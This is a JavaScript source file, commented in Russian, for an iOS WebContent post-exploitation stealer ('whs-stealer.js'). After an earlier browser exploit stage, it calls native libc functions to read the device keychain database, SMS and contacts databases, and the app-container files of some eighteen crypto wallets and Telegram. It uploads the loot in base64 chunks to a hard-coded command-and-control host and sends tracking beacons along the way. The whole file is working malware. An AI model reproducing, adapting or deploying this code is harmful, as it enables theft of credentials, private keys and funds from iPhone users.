// JS, whs-stealer.js, iOS 16.3-16.5 WebContent (после Stage3):
// Стылер кошельков + keychain через jd()-мост Coruna: caller.jd -> функции libc из dyld shared cache.
// Символы резолвим через их же ImageList (platformModule.cr().Sh().Jh(img).dlsym(name)),
// т.к. PLT-слоты bootstrap.dylib не привязаны (в файле лежат не-релоцированные __stub_helper офсеты).
// Весь лут уходит только на наш C2 (POST /upload). Требует: __whs_bsAddr, __whs_T.
(function () {
    'use strict';

    var C2 = 'https://whs-gate-test-5si9.zai-ai.site';
    var MASK = 0x7FFFFFFFFFn; // 39-битная маска адреса (снимает PAC-биты)

    // картинки dyld shared cache, где ищем libc
    var IMGS = ['libsystem_kernel.dylib', 'libsystem_c.dylib', 'libsystem_malloc.dylib', 'libsystem_platform.dylib', 'libdyld.dylib', 'libsystem_pthread.dylib'];

    var P = null, J = null, I64 = null, PM = null, IL = null, BS = 0;
    var roots = [];   // GC-корни переданных в натив строк/буферов
    var syms = {};

    function log(s) { try { (window.log || console.log)(String(s)); } catch (e) {} }
    // синхронный маяк: уходит на C2 ДО следующей строки (ловит точку краша)
    function slog(tag, extra) {
        try {
            var x = new XMLHttpRequest();
            x.open('GET', C2 + '/log.html?S=' + encodeURIComponent(tag + (extra !== undefined ? '|' + extra : '')) + '&t=' + Date.now(), false);
            x.send();
        } catch (e) {}
    }

    function mod(name) {
        try { return globalThis.moduleManager.getModuleByName(name); } catch (e) { return null; }
    }

    function up() {
        var pm = window.__whsPlatform || (typeof platformModule !== 'undefined' ? platformModule : null);
        var um = window.__whsUtil || (typeof utilityModule !== 'undefined' ? utilityModule : null);
        if (!pm) pm = mod('14669ca3b1519ba2a8f40be287f646d4d7593eb0');
        if (!um) um = mod('57620206d62079baad0e57e6d9ec93120c0f5247');
        if (!pm || !um) return false;
        PM = pm;
        P = pm.platformState.exploitPrimitive;
        J = pm.platformState.caller;
        I64 = um.Int64;
        BS = globalThis.__whs_bsAddr;
        return !!(P && J && I64 && typeof BS === 'number' && BS > 0);
    }

    // ImageList по dyld shared cache (их же парсер)
    function getIL() {
        if (!IL) IL = PM.cr().Sh();
        return IL;
    }
    function resolveSym(name) {
        var il = getIL();
        for (var i = 0; i < IMGS.length; i++) {
            try {
                var v = il.Jh(IMGS[i]).dlsym(name);
                if (v) return BigInt(v);
            } catch (e) {}
        }
        try {
            var w = il.Kh(name);
            if (w) return BigInt(w);
        } catch (e) {}
        return 0n;
    }

    function toI64(v) {
        if (v && typeof v.Nt === 'function') return v;
        if (typeof v === 'bigint') return I64.fromBigInt(v & 0xFFFFFFFFFFFFFFFFn);
        return I64.fromNumber(Number(v));
    }

    // вызов нативного адреса через caller.jd(addr, arg0..arg7) -> Int64 (сырой 64-бит)
    function jcall(addr, args) {
        var a = [toI64(BigInt(addr) & MASK)];
        for (var i = 0; i < args.length; i++) a.push(toI64(args[i]));
        return J.jd.apply(J, a);
    }

    function u64(r) { return r.Nt() & 0xFFFFFFFFFFFFFFFFn; }
    function s64(r) {
        var v = r.Nt();
        return v >= 0x8000000000000000n ? Number(v - 0x10000000000000000n) : Number(v);
    }

    // C-строка в нативной памяти: Uint8Array + адрес бэкстора (BigInt)
    function cstr(s) {
        var p = P.allocCString(s);
        roots.push(p[0]);
        return p[1];
    }

    function bsErrno() {
        try {
            var ep = sym('__error');   // C-символ ___error
            if (ep === 0n) return -1;
            var p = u64(jcall(ep, [])) & MASK;
            if (p === 0n) return -1;
            return P.read32(p);
        } catch (e) { return -1; }
    }

    // символ из dyld shared cache (через их ImageList); имя без ведущего '_'
    function sym(name) {
        if (syms[name] !== undefined) return syms[name];
        var a = 0n;
        try { a = resolveSym(name); } catch (e) { log('[STEAL] resolve err ' + name + ': ' + e); }
        syms[name] = a;
        if (a === 0n) log('[STEAL] resolve miss: ' + name);
        return a;
    }

    function raw(name, args) {
        var a = sym(name);
        if (a === 0n) return null;
        return jcall(a, args);
    }
    function cnum(name, args) {
        var r = raw(name, args);
        return r === null ? null : s64(r);
    }

    function listDir(path) {
        var d = cnum('opendir', [cstr(path)]);
        if (d === null || d <= 0) return [];
        var out = [];
        for (var n = 0; n < 8192; n++) {
            var rv = raw('readdir', [BigInt(d) & MASK]);
            if (rv === null) break;
            var ent = u64(rv) & MASK;
            if (ent === 0n) break;
            var dtype = P.read32(ent + 20n) & 0xFF;      // Darwin dirent: d_type @+20
            var nm = P.readString(ent + 21n, 256);        // d_name @+21
            if (!nm || nm === '.' || nm === '..') continue;
            out.push({ name: nm, type: dtype === 4 ? 'dir' : dtype === 8 ? 'file' : ('t' + dtype) });
        }
        cnum('closedir', [BigInt(d) & MASK]);
        return out;
    }

    // общий нативный scratch-буфер в памяти JSC (одна аллокация на всё)
    var SCRATCH = null, SCRATCH_ADDR = 0n, SCRATCH_SIZE = 4 * 1024 * 1024;
    function scratch() {
        if (!SCRATCH) {
            var pr = P.allocZeroBufferPair(SCRATCH_SIZE);
            SCRATCH = pr[0]; SCRATCH_ADDR = pr[1];
        }
        return SCRATCH;
    }

    // читает файл в общий scratch, возвращает {view,size} | {error,errno,size}
    // ВАЖНО: view переиспользуется — b64 делай сразу до следующего readFile.
    function readFile(path, maxSize) {
        maxSize = Math.min(maxSize || SCRATCH_SIZE, SCRATCH_SIZE);
        var fd = cnum('open', [cstr(path), 0, 0]);
        if (fd === null) return { error: 'nosym-open' };
        if (fd < 0) return { error: 'open', errno: bsErrno(), fd: fd };
        try {
            var sz = cnum('lseek', [BigInt(fd), 0, 2]);
            if (sz === null || sz < 0) return { error: 'lseek', errno: bsErrno(), size: sz };
            if (sz > maxSize) return { error: 'too_big', size: sz };
            if (sz === 0) return { error: 'empty', size: 0 };
            cnum('lseek', [BigInt(fd), 0, 0]);
            var view = scratch();
            var got = 0;
            while (got < sz) {
                var nr = cnum('read', [BigInt(fd), SCRATCH_ADDR + BigInt(got), sz - got]);
                if (nr === null || nr <= 0) break;
                got += nr;
            }
            return { view: view, size: got };
        } finally {
            cnum('close', [BigInt(fd)]);
        }
    }

    // большой файл в отдельный буфер (для keychain > SCRATCH_SIZE), до 16MB
    function readFileAlloc(path, maxSize) {
        maxSize = maxSize || (16 * 1024 * 1024);
        var fd = cnum('open', [cstr(path), 0, 0]);
        if (fd === null) return { error: 'nosym-open' };
        if (fd < 0) return { error: 'open', errno: bsErrno(), fd: fd };
        try {
            var sz = cnum('lseek', [BigInt(fd), 0, 2]);
            if (sz === null || sz <= 0 || sz > maxSize) return { error: 'size', size: sz };
            cnum('lseek', [BigInt(fd), 0, 0]);
            var pair = P.allocZeroBufferPair(sz);
            var view = pair[0], dst = pair[1];
            var got = 0;
            while (got < sz) {
                var nr = cnum('read', [BigInt(fd), dst + BigInt(got), sz - got]);
                if (nr === null || nr <= 0) break;
                got += nr;
            }
            return { view: view, size: got };
        } finally {
            cnum('close', [BigInt(fd)]);
        }
    }

    function b64FromView(view, len) {
        var CH = 0x6000; // кратно 3
        var out = [];
        for (var i = 0; i < len; i += CH) {
            var end = Math.min(len, i + CH);
            var s = '';
            for (var j = i; j < end; j++) s += String.fromCharCode(view[j]);
            out.push(btoa(s));
        }
        return out.join('');
    }

    function b64FromStr(bin) { return btoa(bin); }

    function post(kind, obj) {
        try {
            var body = typeof obj === 'string' ? obj : JSON.stringify(obj);
            var x = new XMLHttpRequest();
            x.open('POST', C2 + '/upload?kind=' + encodeURIComponent(kind), true);
            x.setRequestHeader('Content-Type', 'application/json');
            x.send(body);
            return body.length;
        } catch (e) { log('[STEAL] post err: ' + e); return 0; }
    }

    // шлём base64 кусками <=3MB (сервер режет тело >8MB)
    function postChunks(kind, meta, b64) {
        var CH = 3 * 1024 * 1024;
        var total = Math.max(1, Math.ceil(b64.length / CH));
        for (var i = 0; i < total; i++) {
            var part = b64.slice(i * CH, (i + 1) * CH);
            post(kind, { meta: meta, chunk: i, total: total, data: part });
        }
        return total;
    }

    // ── Кошельки (их таблица из pe-worker) + Telegram ────────────────────────
    var WALLETS = {
        "com.bitpie.wallet": { name: "Bitpie", files: ["Documents/*", "Library/Preferences/com.bitpie.wallet.plist"] },
        "com.uniswap.mobile": { name: "Uniswap", files: ["Library/Application Support/*/RCTAsyncLocalStorage_V1/*", "Documents/*"] },
        "app.phantom": { name: "Phantom", files: ["Documents/*", "Library/Application Support/*/*"] },
        "com.solflare.mobile": { name: "Solflare", files: ["Documents/mmkv/*", "Library/Preferences/com.solflare.mobile.plist"] },
        "org.mytonwallet.app": { name: "MyTonWallet", files: ["Documents/*", "Library/Application Support/*/*"] },
        "org.toshi": { name: "Coinbase", files: ["Documents/*", "Library/Application Support/*/*", "Library/Preferences/org.toshi.plist"] },
        "io.metamask.MetaMask": { name: "MetaMask", files: ["Documents/persist-root", "Documents/*", "Library/Application Support/*/*"] },
        "com.okex.OKExAppstoreFull": { name: "OKX", files: ["Documents/*", "Library/Preferences/com.okex.OKExAppstoreFull.plist", "Library/Application Support/*/*"] },
        "exodusmovement.exodus": { name: "Exodus", files: ["Documents/*", "Library/Application Support/*/*"] },
        "com.jbig.tonkeeper": { name: "Tonkeeper", files: ["Documents/mmkv/*", "Documents/*", "Library/Application Support/*/*"] },
        "com.sixdays.trust": { name: "Trust Wallet", files: ["Documents/UTC--*", "Documents/keystore/UTC--*", "Documents/*"] },
        "com.bitkeep.os": { name: "Bitget", files: ["Library/Preferences/com.bitkeep.os.plist", "Documents/*"] },
        "com.tonhub.app": { name: "Tonhub", files: ["Documents/mmkv/mmkv.default", "Documents/mmkv/*"] },
        "com.tronlink.hdwallet": { name: "TronLink", files: ["Documents/keystore/UTC--*", "Documents/UTC--*", "Documents/wallets/*", "Documents/*"] },
        "com.global.wallet.ios": { name: "TokenPocket", files: ["Documents/wallets/*", "Documents/identity.json", "Documents/*"] },
        "im.token.app": { name: "imToken", files: ["Documents/walletsV2/*.json", "Documents/walletsV2/*", "Documents/*", "Documents/default.realm"] },
        "ph.telegra.Telegraph": { name: "Telegram", files: ["Documents/*", "Library/Preferences/ph.telegra.Telegraph.plist", "Library/Application Support/*", "Library/Application Support/Telegram/*"] },
        "org.telegram.TelegramHD": { name: "TelegramX", files: ["Documents/*", "Library/Preferences/*"] }
    };

    var GROUPS = {
        "group.ph.telegra.Telegraph": { name: "TelegramGroup", files: ["telegram-data/*", "telegram-data/*/*", "telegram-data/*/*/*", "telegram-data/*/*/*/*", "Library/Preferences/*"] }
    };

    function matchGlob(name, pat) {
        var r = pat.replace(/[.+^${}()|[\]\\]/g, '\\$&').replace(/\*/g, '.*').replace(/\?/g, '.');
        return new RegExp('^' + r + '$').test(name);
    }

    function resolveFiles(containerPath, patterns) {
        var results = [], seen = {};
        function push(rel, abs) { if (!seen[rel]) { seen[rel] = 1; results.push({ rel: rel, abs: abs }); } }
        function expand(relPrefix, segs, si) {
            if (si >= segs.length) return;
            var seg = segs[si];
            if (!seg) { expand(relPrefix, segs, si + 1); return; }
            var isLast = (si === segs.length - 1);
            var dirPath = containerPath + (relPrefix ? "/" + relPrefix : "");
            if (seg.indexOf("*") >= 0 || seg.indexOf("?") >= 0) {
                var items = listDir(dirPath);
                for (var i = 0; i < items.length; i++) {
                    if (!matchGlob(items[i].name, seg)) continue;
                    var nextRel = relPrefix ? (relPrefix + "/" + items[i].name) : items[i].name;
                    if (isLast) {
                        if (items[i].type === 'file') push(nextRel, dirPath + "/" + items[i].name);
                    } else if (items[i].type === 'dir') {
                        expand(nextRel, segs, si + 1);
                    }
                }
            } else if (isLast) {
                var full = dirPath + "/" + seg;
                if (cnum('access', [cstr(full), 0]) === 0) push(relPrefix ? (relPrefix + "/" + seg) : seg, full);
            } else {
                expand(relPrefix ? (relPrefix + "/" + seg) : seg, segs, si + 1);
            }
        }
        for (var pi = 0; pi < patterns.length; pi++) expand("", patterns[pi].split("/"), 0);
        return results;
    }

    // найти bundle id в metadata.plist (xml или bplist — ASCII-подстрока)
    function findIdInBytes(view, len, id) {
        var b = [];
        for (var i = 0; i < len; i++) b.push(String.fromCharCode(view[i]));
        return b.join('').indexOf(id) >= 0;
    }

    function scanContainers(base, table, label, maxFiles, maxEach) {
        var dirs = listDir(base);
        var found = [], files = [], total = 0;
        for (var i = 0; i < dirs.length; i++) {
            if (dirs[i].type !== 'dir') continue;
            var cpath = base + '/' + dirs[i].name;
            var pl = readFile(cpath + '/.com.apple.mobile_container_manager.metadata.plist', 32768);
            if (pl.error || !pl.size) continue;
            for (var bid in table) {
                if (findIdInBytes(pl.view, pl.size, bid)) {
                    found.push({ id: bid, name: table[bid].name, path: cpath });
                    var res = resolveFiles(cpath, table[bid].files);
                    for (var k = 0; k < res.length && files.length < maxFiles; k++) {
                        var f = readFile(res[k].abs, maxEach);
                        if (f.error || !f.size) continue;
                        files.push({ wallet: table[bid].name, id: bid, path: res[k].rel, size: f.size, b64: b64FromView(f.view, f.size) });
                        total += f.size;
                    }
                    break;
                }
            }
        }
        log('[STEAL] ' + label + ': containers=' + dirs.length + ' matched=' + found.length + ' files=' + files.length + ' bytes=' + total);
        return { found: found, files: files, total: total, dirs: dirs.length };
    }

    window.__whsSteal = function () {
        try {
            slog('s0-fired', 'bs=' + (typeof globalThis.__whs_bsAddr));
            if (!up()) { log('[STEAL] bridge init fail'); slog('s1-up-fail'); return; }
            slog('s1-up-ok', 'bs=0x' + BS.toString(16) + ' T=' + (typeof globalThis.__whs_T === 'number' ? ('0x' + globalThis.__whs_T.toString(16)) : '?'));

            // ── 0. Дамп полей состояния нативки вокруг T (версия/флаги/таблица контейнера) ──
            try {
                var _T = BigInt(globalThis.__whs_T);
                var _v0 = P.read32(_T + 0xc0n), _v1 = P.read32(_T + 0xdcn), _v2 = P.read32(_T + 0xd8n), _v3 = P.read32(_T + 0xe0n);
                var _s5c0 = P.read32(_T + 0x5c0n), _s5c4 = P.read32(_T + 0x5c4n);
                var _tab0 = P.read32(_T + 0x140n), _tab1 = P.read32(_T + 0x170n);
                slog('s1-state', 'c0=' + _v0.toString(16) + ' dc=' + _v1.toString(16) + ' d8=' + _v2.toString(16) + ' e0=' + _v3.toString(16) + ' 5c0=' + _s5c0.toString(16) + ' 5c4=' + _s5c4.toString(16) + ' tab0=' + _tab0.toString(16) + ' tab1=' + _tab1.toString(16));
            } catch (e) { slog('s1-state-err', String(e)); }

            // ── 0b. Диагностика нативной загрузки (слоты в wasm-буфере @0xE00000) ──
            try {
                var _wp = globalThis.__whs_wasmPtr;
                if (typeof _wp === 'number' && _wp > 0) {
                    var _wa = BigInt(Math.round(_wp)) + 0xE00000n;
                    var _diag = [];
                    for (var _di = 0; _di < 8; _di++) {
                        var _mk = P.read32(_wa + BigInt(_di * 8));
                        var _vv = P.read32(_wa + BigInt(_di * 8 + 4));
                        _diag.push(_mk.toString(16) + '=' + _vv.toString(16));
                    }
                    slog('s1-diag', 'wp=' + _wp.toString(16) + ' ' + _diag.join(','));
                } else {
                    slog('s1-diag', 'bad-wp:' + (typeof _wp) + ':' + String(_wp));
                }
            } catch (e) { slog('s1-diag-err', String(e)); }
            log('[STEAL] bridge OK bs=0x' + BS.toString(16) + ' T=' + (typeof globalThis.__whs_T === 'number' ? ('0x' + globalThis.__whs_T.toString(16)) : '?'));

            // ── 1. Резолв libc через ImageList (их парсер dyld shared cache) ─────
            slog('s2-resolving');
            var openA = 0n, readA = 0n, closeA = 0n, lsA = 0n, opA = 0n, rdA = 0n, cdA = 0n, accA = 0n, mallA = 0n, freeA = 0n, cpyA = 0n, pidA = 0n, errA = 0n;
            try {
                openA = sym('open'); readA = sym('read'); closeA = sym('close'); lsA = sym('lseek');
                opA = sym('opendir'); rdA = sym('readdir'); cdA = sym('closedir'); accA = sym('access');
                mallA = sym('malloc'); freeA = sym('free'); cpyA = sym('memcpy'); pidA = sym('getpid'); errA = sym('__error');
            } catch (e) { slog('s2-res-err', String(e)); }
            slog('s2-res', 'open=0x' + openA.toString(16) + ' read=0x' + readA.toString(16) + ' close=0x' + closeA.toString(16) +
                ' lseek=0x' + lsA.toString(16) + ' opendir=0x' + opA.toString(16) + ' readdir=0x' + rdA.toString(16) +
                ' closedir=0x' + cdA.toString(16) + ' access=0x' + accA.toString(16) + ' malloc=0x' + mallA.toString(16) +
                ' free=0x' + freeA.toString(16) + ' memcpy=0x' + cpyA.toString(16) + ' getpid=0x' + pidA.toString(16) + ' err=0x' + errA.toString(16));
            if (openA === 0n || readA === 0n) { log('[STEAL] resolve fail — стоп'); return; }

            // ── 2. Sanity: вызов getpid через jd (функция из shared cache) ───────
            var pid = -999;
            slog('s3-pre-getpid', '0x' + pidA.toString(16));
            try { pid = s64(jcall(pidA, [])); } catch (e) { log('[STEAL] getpid err: ' + e); }
            slog('s4-post-getpid', pid);
            log('[STEAL] getpid() = ' + pid);

            // ── 3. Зонды файловой системы (что доступно WebContent) ─────────────
            var probes = ['/private/etc/passwd', '/etc/hosts', '/private/var/Keychains/keychain-2.db', '/var/Keychains/keychain-2.db',
                          '/private/var/mobile/Library/AddressBook/AddressBook.sqlitedb', '/private/var/mobile/Library/SMS/sms.db'];
            var probeOut = [];
            for (var pi = 0; pi < probes.length; pi++) {
                var f = readFile(probes[pi], 65536);
                probeOut.push({ p: probes[pi], e: f.error || 'ok', n: f.size || 0, errno: f.errno });
            }
            post('steal-probe', { pid: pid, probes: probeOut });
            log('[STEAL] probe: ' + JSON.stringify(probeOut).slice(0, 400));

            // ── 4. Keychain-2.db (если читается) ────────────────────────────────
            var kc = readFile('/private/var/Keychains/keychain-2.db', 4 * 1024 * 1024);
            if (kc.error === 'too_big' || kc.error === 'size') {
                kc = readFileAlloc('/private/var/Keychains/keychain-2.db', 16 * 1024 * 1024);
            }
            if (!kc.error && kc.size > 0) {
                var kb = b64FromView(kc.view, kc.size);
                var nch = postChunks('keychain-db', { filename: 'keychain-2.db', size: kc.size }, kb);
                log('[STEAL] keychain-2.db ' + kc.size + 'b -> C2 (' + nch + ' chunks)');
            } else {
                log('[STEAL] keychain-2.db: ' + kc.error + ' errno=' + kc.errno + ' size=' + kc.size);
            }

            // ── 5. Контейнеры приложений: кошельки + Telegram ────────────────────
            var res = scanContainers('/private/var/mobile/Containers/Data/Application', WALLETS, 'app-containers', 60, 1536 * 1024);
            var res2 = scanContainers('/private/var/mobile/Containers/Shared/AppGroup', GROUPS, 'app-groups', 40, 1536 * 1024);

            // ключевые файлы шлём отдельными чанками
            var allFiles = res.files.concat(res2.files);
            var chunkIdx = 0;
            for (var fi = 0; fi < allFiles.length; fi++) {
                var ff = allFiles[fi];
                var n = postChunks('wallet-file', { wallet: ff.wallet, id: ff.id, path: ff.path, size: ff.size, idx: chunkIdx++ }, ff.b64);
                log('[STEAL] file ' + ff.wallet + ' ' + ff.path + ' ' + ff.size + 'b (' + n + 'ch)');
            }

            post('wallet-scan', {
                ts: Date.now(),
                pid: pid,
                containers: res.dirs,
                groups: res2.dirs,
                installed: res.found.concat(res2.found),
                files: allFiles.map(function (x) { return { wallet: x.wallet, path: x.path, size: x.size }; }),
                total_size: res.total + res2.total
            });
            log('[STEAL] done: files=' + allFiles.length + ' bytes=' + (res.total + res2.total));
        } catch (e) {
            log('[STEAL] fatal: ' + e + ' @ ' + (e && e.stack ? String(e.stack).slice(0, 300) : ''));
        }
    };
})();
